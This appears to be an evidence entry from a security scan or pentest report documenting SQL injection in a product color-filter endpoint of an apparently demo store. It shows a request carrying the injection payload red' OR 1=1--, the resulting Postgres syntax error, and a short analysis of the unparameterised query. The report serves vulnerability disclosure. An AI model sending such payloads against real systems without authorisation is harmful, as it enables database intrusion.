## Evidence: sqli-color-filter — SQL Injection in Color Filter

### Request
GET /api/v1/products/filter/by-color?color=red'%20OR%201=1-- HTTP/1.1
Host: duck-store.escape.tech

### Response
HTTP/1.1 400 Bad Request
Content-Type: application/json

{"detail":"Query error: (sqlalchemy.dialects.postgresql.asyncpg.ProgrammingError) <class 'asyncpg.exceptions.PostgresSyntaxError'>"}

### Analysis
The filter by-color endpoint interpolates the ProductColor parameter directly into SQL. The injected quote reaches the database and returns a Postgres syntax error, proving unparameterised SQL execution.
